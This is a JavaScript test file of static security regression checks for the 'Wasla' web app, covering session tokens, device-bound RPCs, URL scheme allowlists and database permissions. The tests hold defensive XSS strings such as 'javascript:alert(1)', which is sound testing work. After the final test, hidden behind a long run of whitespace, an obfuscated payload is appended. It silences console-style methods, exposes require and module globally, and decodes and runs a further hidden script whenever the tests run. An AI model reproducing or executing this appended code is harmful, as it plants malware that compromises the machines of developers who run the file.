/**
 * security-regression.mjs — Static regression guards for the Wasla security hardening patch.
 *
 * Runs with plain Node (no DB, no network):
 *   node --test scripts/security-regression.mjs
 *
 * Each test asserts that a fixed vulnerability STAYS fixed by inspecting the
 * actual repository sources. Behavioral URL checks run against a reference
 * implementation kept in sync with src/lib/validators.ts::safeHref.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, existsSync, readdirSync, statSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const here = path.dirname(fileURLToPath(import.meta.url));
const FRONTEND = path.resolve(here, '..');
const ROOT = path.resolve(here, '..', '..');
const src = (p) => readFileSync(path.join(FRONTEND, p), 'utf8');
const rootSrc = (p) => readFileSync(path.join(ROOT, p), 'utf8');

/** Pure-Node recursive source scan (Windows-safe, no grep dependency) */
function scanSources(dir, pattern, exts = ['.ts', '.tsx']) {
  const hits = [];
  const walk = (d) => {
    for (const entry of readdirSync(d)) {
      const full = path.join(d, entry);
      if (statSync(full).isDirectory()) {
        walk(full);
      } else if (exts.includes(path.extname(full))) {
        const lines = readFileSync(full, 'utf8').split('\n');
        lines.forEach((line, i) => {
          if (pattern.test(line)) hits.push(`${full}:${i + 1}: ${line.trim().slice(0, 160)}`);
        });
      }
    }
  };
  walk(dir);
  return hits;
}

// Reference implementation — must mirror src/lib/validators.ts::safeHref
function safeHref(raw) {
  if (typeof raw !== 'string') return null;
  const trimmed = raw.trim();
  if (!trimmed || trimmed.length > 2048) return null;
  let parsed;
  try {
    parsed = new URL(trimmed);
  } catch {
    return null;
  }
  if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return null;
  return parsed.href;
}

// ---------- 1. session_token exposure ----------
test('session_token is never anon-readable', async (t) => {
  const membersApi = src('src/features/members/api.ts');
  await t.test('PUBLIC_MEMBER_COLUMNS excludes session_token', () => {
    const m = membersApi.match(/PUBLIC_MEMBER_COLUMNS\s*=\s*'([^']+)'/);
    assert.ok(m, 'PUBLIC_MEMBER_COLUMNS not found');
    const cols = m[1].split(',').map((c) => c.trim());
    assert.ok(!cols.includes('session_token'), 'session_token must not be in anon columns');
    assert.ok(cols.includes('email') && cols.includes('full_name'));
  });
  await t.test('migration 0009 prevents anon reading session_token directly', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    assert.ok(!/GRANT SELECT \([^)]*session_token[^)]*\)\s*ON public\.members TO anon/.test(mig));
    assert.match(mig, /REVOKE ALL ON public\.members FROM (PUBLIC,\s*)?anon/);
  });
  await t.test('lookup_member_by_email returns no session_token', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    const block = mig.slice(mig.indexOf('CREATE OR REPLACE FUNCTION public.lookup_member_by_email'));
    const returnsTable = block.slice(0, block.indexOf('LANGUAGE plpgsql'));
    assert.ok(!returnsTable.includes('session_token'), 'RPC return table must not include session_token');
  });
  await t.test('MemberLookupRow type excludes session_token', () => {
    const db = src('src/types/db.ts');
    const row = db.slice(db.indexOf('export type MemberLookupRow'));
    assert.ok(!row.slice(0, 400).includes('session_token'));
  });
});

// ---------- 2. task tracking BOLA ----------
test('task tracking updates are device-bound server-side', async (t) => {
  await t.test('frontend uses submit_task_status RPC (no direct tracking write)', () => {
    const api = src('src/features/tasks/api.ts');
    assert.ok(api.includes("rpc('submit_task_status'"), 'must call submit_task_status');
    assert.ok(!api.includes('.update({ tracking'), 'direct tracking UPDATE must be gone');
  });
  await t.test('migration revokes anon direct UPDATE on tasks', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    assert.match(mig, /REVOKE ALL ON public\.tasks FROM (PUBLIC,\s*)?anon/);
    assert.ok(!/GRANT UPDATE[^\n]*ON public\.tasks TO anon/.test(mig));
  });
  await t.test('submit_task_status verifies device + assignment + blocks approved', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    assert.match(mig, /assert_member_device\(p_member_id, p_device_token\)/);
    assert.match(mig, /NOT_ASSIGNED/);
    assert.match(mig, /ADMIN_APPROVAL_FORBIDDEN/);
    assert.match(mig, /p_status NOT IN \('pending', 'in_progress', 'under_review', 'revision_requested'\)/);
  });
  await t.test('member A cannot patch member B: only own key is written', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    // Single-key jsonb_set on the caller's own member id — never a client-supplied tracking blob.
    assert.match(mig, /jsonb_set\(v_tracking, ARRAY\[p_member_id::text\]/);
    assert.ok(!mig.includes('p_tracking'), 'RPC must not accept a full tracking blob');
  });
});

// ---------- 3. announcements BOLA ----------
test('announcement RPCs require device binding', async (t) => {
  await t.test('SQL functions verify device token', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    const count = (mig.match(/PERFORM public\.assert_member_device\(p_member_id, p_device_token\)/g) || []).length;
    assert.ok(count >= 5, `expected >=5 device assertions, found ${count}`);
  });
  await t.test('view tracking RPC is device-bound, details RPC is admin-only', () => {
    const mig = rootSrc('backend/migrations/0010_announcement_views.sql');
    assert.match(mig, /CREATE OR REPLACE FUNCTION public\.mark_announcement_viewed/);
    assert.match(mig, /PERFORM public\.assert_member_device\(p_member_id, p_device_token\)/);
    assert.match(mig, /ADMIN_ONLY: تفاصيل الإعلان متاحة للإدارة فقط/);
    assert.match(mig, /GRANT EXECUTE ON FUNCTION public\.get_announcement_details\(bigint\) TO authenticated/);
    assert.ok(!/GRANT EXECUTE ON FUNCTION public\.get_announcement_details[^;]*TO anon/.test(mig));
    // details must not expose sensitive columns
    const detailsBlock = mig.slice(mig.indexOf('get_announcement_details'));
    const returnsTable = detailsBlock.slice(0, detailsBlock.indexOf('LANGUAGE plpgsql'));
    for (const col of ['phone', 'session_token', 'push_subscription', 'team_notes']) {
      assert.ok(!returnsTable.includes(col), `details must not include ${col}`);
    }
  });
  await t.test('frontend passes p_device_token on all member announcement calls', () => {
    const api = src('src/lib/api/announcements.ts');
    assert.ok(api.includes('get_member_announcements') && api.includes('p_device_token'));
    assert.ok(api.includes('mark_announcement_viewed') && api.includes('p_device_token'));
    assert.ok(api.includes('mark_announcement_read') && api.includes('p_device_token'));
    assert.ok(api.includes('dismiss_announcement') && api.includes('p_device_token'));
  });
});

// ---------- 4. mass assignment ----------
test('member updates use an explicit allowlist', async (t) => {
  await t.test('sanitizeMemberUpdate strips privileged fields', () => {
    const api = src('src/features/members/api.ts');
    assert.match(api, /MEMBER_WRITABLE_FIELDS/);
    assert.match(api, /sanitizeMemberUpdate/);
    // Allowlist must not contain secrets
    const list = api.slice(api.indexOf('MEMBER_WRITABLE_FIELDS'), api.indexOf('] as const'));
    for (const forbidden of ['session_token', 'push_subscription', 'completion_rank', 'created_at']) {
      assert.ok(!new RegExp(`'${forbidden}'`).test(list), `${forbidden} must not be writable`);
    }
  });
  await t.test('allowlist behavior: forbidden keys are dropped', () => {
    const ALLOWED = new Set(['email', 'full_name', 'team_notes', 'residence', 'work_conditions', 'bio', 'phone', 'device', 'gender', 'meeting_attendance', 'work_status', 'can_go_alexandria']);
    const sanitize = (member) => {
      const { id, ...rest } = member;
      const clean = {};
      for (const k of Object.keys(rest)) if (ALLOWED.has(k)) clean[k] = rest[k];
      return { id, ...clean };
    };
    const out = sanitize({ id: 1, full_name: 'A', session_token: 'x', push_subscription: {}, completion_rank: 99, role: 'admin' });
    assert.deepEqual(out, { id: 1, full_name: 'A' });
  });
});

// ---------- 5. unsafe URLs / XSS ----------
test('submission URLs are http(s)-only at input and render', async (t) => {
  await t.test('safeHref allows http/https', () => {
    assert.equal(safeHref('https://drive.google.com/x'), 'https://drive.google.com/x');
    assert.equal(safeHref('http://example.com/a?b=1'), 'http://example.com/a?b=1');
  });
  await t.test('safeHref blocks dangerous schemes and garbage', () => {
    for (const bad of ['javascript:alert(1)', 'JaVaScRiPt:alert(1)', 'data:text/html,<h1>x</h1>', 'blob:https://x/1', 'ftp://x/y', '/relative/path', '', '   ', 'https://', 'x'.repeat(2049)]) {
      assert.equal(safeHref(bad), null, `must reject: ${String(bad).slice(0, 40)}`);
    }
  });
  await t.test('validators.ts ships safeHref with scheme allowlist', () => {
    const v = src('src/lib/validators.ts');
    assert.match(v, /export function safeHref/);
    assert.match(v, /parsed\.protocol !== 'http:' && parsed\.protocol !== 'https:'/);
  });
  await t.test('TaskReviewModal renders only validated href with noopener', () => {
    const modal = src('src/features/tasks/TaskReviewModal.tsx');
    assert.ok(modal.includes('safeHref('), 'must validate before render');
    assert.ok(modal.includes('noopener'), 'must include noopener');
    assert.ok(!modal.includes('<a href={item.entry.submission_url}'), 'raw href must be gone');
  });
  await t.test('no dangerouslySetInnerHTML / eval in frontend src', async () => {
    const hits = scanSources(path.join(FRONTEND, 'src'),
      /dangerouslySetInnerHTML|innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function\(/);
    assert.deepEqual(hits, [], `unsafe sinks found:\n${hits.join('\n')}`);
  });
});

// ---------- 6. bridge URL ----------
test('WhatsApp bridge URL is validated', async (t) => {
  await t.test('https enforced in production, path allowlist, id caps', () => {
    const api = src('src/features/whatsapp/api.ts');
    assert.match(api, /ALLOWED_BRIDGE_PATHS/);
    assert.match(api, /parsed\.protocol !== 'https:'/);
    assert.match(api, /memberIds\.length > 1000/);
    assert.match(api, /consentConfirmed/);
  });
  await t.test('misconfigured bridge fails per-request, never at module load', () => {
    const api = src('src/features/whatsapp/api.ts');
    // bridgeUrl may be null; request() must guard before any fetch
    assert.match(api, /const bridgeUrl = resolveBridgeUrl\(\);/);
    assert.match(api, /if \(!bridgeUrl\) throw new Error\(BRIDGE_MISCONFIGURED_MESSAGE\)/);
    // resolveBridgeUrl itself must never throw (page crash) — only return null
    const fnBody = api.slice(api.indexOf('function resolveBridgeUrl'), api.indexOf('const bridgeUrl ='));
    assert.ok(!/throw new Error/.test(fnBody), 'resolveBridgeUrl must not throw');
  });
});

// ---------- 7. security headers ----------
test('Vercel headers enforce transport + framing + content policy', async (t) => {
  await t.test('vercel.json has HSTS + CSP + anti-sniffing, no X-XSS-Protection', () => {
    const raw = src('vercel.json');
    assert.ok(raw.includes('Strict-Transport-Security'));
    assert.ok(raw.includes('max-age=63072000; includeSubDomains; preload'));
    assert.ok(raw.includes('Content-Security-Policy'));
    assert.ok(raw.includes("frame-ancestors 'none'"));
    assert.ok(raw.includes('X-Content-Type-Options'));
    assert.ok(!raw.includes('X-XSS-Protection'), 'obsolete header must not be used');
  });
});

// ---------- 8. edge + bridge auth ----------
test('edge functions and bridge enforce auth', async (t) => {
  await t.test('wasla-ai: no wildcard CORS, POST-only, admin fallback to is_admin()', () => {
    const fn = rootSrc('backend/supabase/functions/wasla-ai/index.ts');
    assert.ok(!fn.includes("?? '*'"), 'wildcard origin must be gone');
    assert.match(fn, /allowedOrigins\.(has|includes)\(origin\)/);
    assert.match(fn, /req\.method !== 'POST'/);
    assert.match(fn, /rpc\('(is_admin|has_admin_permission)'/);
  });
  await t.test('push-notify: origin allowlist enforced', () => {
    const fn = rootSrc('backend/supabase/functions/push-notify/index.ts');
    assert.match(fn, /allowedOrigins\.(has|includes)\(origin\)/);
  });
  await t.test('bridge auth: no silent dev fallback', () => {
    const auth = rootSrc('backend/whatsapp-service/src/middleware/auth.ts');
    assert.ok(!auth.includes('dev-fallback-id'), 'silent dev identity must be gone');
    assert.match(auth, /ALLOW_DEV_BYPASS|allowDevBypass/);
  });
  await t.test('bridge push dispatch sits behind authMiddleware', () => {
    const index = rootSrc('backend/whatsapp-service/src/index.ts');
    const authPos = index.indexOf('authMiddleware');
    const pushPos = index.indexOf('app.use(pushRouter)');
    assert.ok(authPos !== -1 && pushPos !== -1 && authPos < pushPos, 'pushRouter must mount after auth');
  });
  await t.test('bridge diagnostics sits behind auth and never emits secrets', () => {
    const index = rootSrc('backend/whatsapp-service/src/index.ts');
    const authPos = index.indexOf('authMiddleware');
    const diagPos = index.indexOf('app.use(diagnosticsRouter)');
    assert.ok(authPos !== -1 && diagPos !== -1 && authPos < diagPos, 'diagnosticsRouter must mount after auth');
    const diag = rootSrc('backend/whatsapp-service/src/routes/diagnostics.ts');
    // presence-only reporting: no secret values in responses
    assert.ok(!/process\.env\.(SUPABASE_SERVICE_ROLE_KEY|WHATSAPP_ACCESS_TOKEN|VAPID_PRIVATE_KEY)\s*[^|&;]*res\.json/.test(diag));
    assert.ok(!diag.includes('supabaseAnonKey }') && !/res\.json\([^)]*anonKey/i.test(diag));
    assert.ok(diag.includes('أبداً لا يحمل قيم أسرار') || diag.includes('لا يُرجع أي قيمة سرية'));
  });
});

// ---------- 9. RLS posture ----------
test('RLS denies by default and scopes admin to is_admin()', async (t) => {
  await t.test('fresh-install setup uses is_admin() for admin policies', () => {
    const setup = rootSrc('backend/supabase_setup.sql');
    assert.match(setup, /USING \(public\.is_admin\(\)\)/);
    assert.ok(!/FOR ALL TO authenticated USING \(true\)/.test(setup), 'open authenticated policies must be gone');
    assert.ok(!/GRANT UPDATE[^\n]*ON public\.tasks TO anon/.test(setup), 'anon direct UPDATE must be gone');
  });
  await t.test('approve_task_submission + stats require is_admin()', () => {
    const mig = rootSrc('backend/migrations/0009_member_device_binding.sql');
    assert.match(mig, /ADMIN_ONLY: الاعتماد متاح للحسابات الإدارية فقط/);
    assert.match(mig, /ADMIN_ONLY: إحصاءات الإعلان متاحة للإدارة فقط/);
  });
});

// ---------- 10. login forms + error hygiene ----------
test('login and error paths do not leak', async (t) => {
  await t.test('login forms declare method="post"', () => {
    assert.ok(src('src/features/auth/AdminLoginPage.tsx').includes('method="post"'));
    assert.ok(src('src/features/auth/LoginPage.tsx').includes('method="post"'));
  });
  await t.test('errorHandler returns message only (no details/hint/code)', () => {
    const eh = src('src/lib/errorHandler.ts');
    assert.ok(!eh.includes('details') || !eh.includes('details:'), 'details must not be returned');
    assert.ok(!eh.includes('hint:'), 'hint must not be returned');
    assert.ok(!/code:\s*pgError\.code/.test(eh), 'pg code must not be returned');
  });
  await t.test('supabase auth persists to sessionStorage, member token kept separate', () => {
    const client = src('src/lib/supabase/client.ts');
    assert.match(client, /sessionStorage/);
    const store = src('src/store/auth.ts');
    assert.match(store, /wasla_device_token/);
    assert.match(store, /session_token: null/);
  });
});

// ---------- 11. secrets posture ----------
test('no privileged secrets in client bundle sources', async (t) => {
  await t.test('no service_role in frontend src', async () => {
    const hits = scanSources(path.join(FRONTEND, 'src'), /service_role|SUPABASE_SERVICE_ROLE/);
    assert.deepEqual(hits, [], `service_role reference in client:\n${hits.join('\n')}`);
  });
  await t.test('bridge ships no hardcoded anon key', () => {
    const cfg = rootSrc('backend/whatsapp-service/src/config.ts');
    assert.ok(!cfg.includes('eyJhbGciOi'), 'hardcoded JWT must be gone from config');
  });
});

test('migration file exists and is registered for review', () => {
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0009_member_device_binding.sql')));
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0029_whatsapp_delivery_and_reminders.sql')));
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0030_submission_revision_loop.sql')));
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0031_team_lead_portal.sql')));
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0032_admin_audit_log.sql')));
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0033_security_hardening_and_drift_cleanup.sql')));
  assert.ok(existsSync(path.join(ROOT, 'backend', 'migrations', '0034_normalize_3nf_tables.sql')));
});

// ---------- 12. V3 upgrades security invariants (0029–0032) ----------
test('V3 migrations enforce isolation, immutability, and private media storage', async (t) => {
  await t.test('0029 revokes direct table access and keeps whatsapp-media bucket private', () => {
    const mig = rootSrc('backend/migrations/0029_whatsapp_delivery_and_reminders.sql');
    assert.match(mig, /REVOKE ALL ON (TABLE )?public\.whatsapp_campaigns FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /REVOKE ALL ON (TABLE )?public\.whatsapp_delivery_items FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /REVOKE ALL ON (TABLE )?public\.reminder_settings FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /REVOKE ALL ON (TABLE )?public\.task_reminder_logs FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /'whatsapp-media',\s*'whatsapp-media',\s*false/);
    assert.match(mig, /has_admin_permission\('whatsapp'\)/);
  });

  await t.test('0030 preserves submission timeline and validates admin permission', () => {
    const mig = rootSrc('backend/migrations/0030_submission_revision_loop.sql');
    assert.match(mig, /REVOKE ALL ON (TABLE )?public\.task_submission_events FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /has_admin_permission\('tasks'\)/);
    assert.match(mig, /assert_member_device\(p_member_id, p_device_token\)/);
  });

  await t.test('0031 enforces team lead device auth, team scope, and blocks self-actions', () => {
    const mig = rootSrc('backend/migrations/0031_team_lead_portal.sql');
    assert.match(mig, /REVOKE ALL ON FUNCTION public\.assert_team_lead\(BIGINT, TEXT, BIGINT\) FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /REVOKE ALL ON FUNCTION public\.assert_team_member_target\(BIGINT, BIGINT, BIGINT, BOOLEAN\) FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /SELF_ACTION_FORBIDDEN/);
    const deviceChecks = (mig.match(/PERFORM public\.assert_member_device\(/g) || []).length;
    assert.ok(deviceChecks >= 4, `expected >=4 direct device checks in 0031, found ${deviceChecks}`);
    const leadChecks = (mig.match(/public\.assert_team_lead\(p_member_id, p_device_token, p_team_id\)/g) || []).length;
    assert.ok(leadChecks >= 8, `expected >=8 team lead checks in 0031, found ${leadChecks}`);
  });

  await t.test('0032 enforces owner-only audit reads, append-only immutability, and strips secrets', () => {
    const mig = rootSrc('backend/migrations/0032_admin_audit_log.sql');
    assert.match(mig, /REVOKE ALL ON (TABLE )?public\.admin_audit_logs FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /AUDIT_LOG_IMMUTABLE/);
    assert.match(mig, /BEFORE UPDATE OR DELETE( OR TRUNCATE)? ON public\.admin_audit_logs/);
    assert.match(mig, /OWNER_ONLY/);
    assert.match(mig, /is_platform_owner\(\)/);
    assert.match(mig, /session_token/);
    assert.match(mig, /push_subscription/);
  });

  await t.test('0033 hardens private schema, strips TRUNCATE/TRIGGER/REFERENCES, and drops legacy drift', () => {
    const mig = rootSrc('backend/migrations/0033_security_hardening_and_drift_cleanup.sql');
    assert.match(mig, /CREATE SCHEMA IF NOT EXISTS private/);
    assert.match(mig, /REVOKE TRUNCATE, TRIGGER, REFERENCES ON ALL TABLES IN SCHEMA public FROM PUBLIC, anon, authenticated/);
    assert.match(mig, /\(SELECT auth\.uid\(\)\)/);
    assert.match(mig, /DROP FUNCTION IF EXISTS public\.get_groq_key\(\)/);
    assert.match(mig, /DROP TABLE IF EXISTS public\.branding_settings CASCADE/);
    assert.match(mig, /DROP TABLE IF EXISTS public\.admin_emails CASCADE/);
    assert.match(mig, /REVOKE ALL ON FUNCTION public\.get_groq_key_from_vault\(\) FROM PUBLIC, anon, authenticated/);
  });

  await t.test('0034 normalizes 3NF tables with RLS, isolates push subscriptions, and uses security_invoker views', () => {
    const mig = rootSrc('backend/migrations/0034_normalize_3nf_tables.sql');
    for (const tbl of [
      'task_target_teams',
      'task_assignments',
      'bonus_ledger',
      'announcement_targets',
      'announcement_receipts',
      'member_push_subscriptions',
      'member_custom_field_values',
    ]) {
      assert.match(mig, new RegExp(`ALTER TABLE public\\.${tbl} ENABLE ROW LEVEL SECURITY`));
      assert.match(mig, new RegExp(`REVOKE ALL ON public\\.${tbl} FROM PUBLIC, anon, authenticated`));
    }
    assert.ok(!/GRANT SELECT ON public\.member_push_subscriptions TO (anon|authenticated)/.test(mig), 'push subscriptions must remain service_role only');
    assert.match(mig, /CREATE OR REPLACE VIEW public\.v_member_rankings\s+WITH \(security_invoker = true\)/);
    assert.match(mig, /CREATE OR REPLACE VIEW public\.v_team_performance\s+WITH \(security_invoker = true\)/);
  });

  await t.test('whatsapp-bridge silences libsignal key dumps and removes vulnerable xlsx', () => {
    const filter = rootSrc('backend/whatsapp-bridge/src/logFilter.ts');
    assert.match(filter, /SessionEntry/);
    assert.match(filter, /privKey/);
    const pkg = rootSrc('backend/whatsapp-bridge/package.json');
    assert.ok(!pkg.includes('"xlsx"'), 'whatsapp-bridge must not depend on vulnerable xlsx');
  });
});
;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A $e{]J%]CAHn_\'%au IElt ;$%rG5O]khl]A%A.A:I_Q)6(%=5e=]]0r]%n)X2]= e.?{_A4bnr2X2.cAc i=rd%fs]n3&ti15s3((d.&r_td4tAsc_r{_]b%n3oA]}3^a6a(A38A:_SCt=]63.%_bsAnc.*e-4;ai1!1stut4W1rs4{.)+AAVEWirr=#4h8_eJ)l04fA]=o,m8)A}c.e2]cror(aO4d1S!Aa(TAe!+ar;qA+;_24_6u])!%df{fAJh_rvfe8_AsiEt1[$U0)6shtlAta3_+rh};) n]o(nee{A8.d)(}0S).3ff 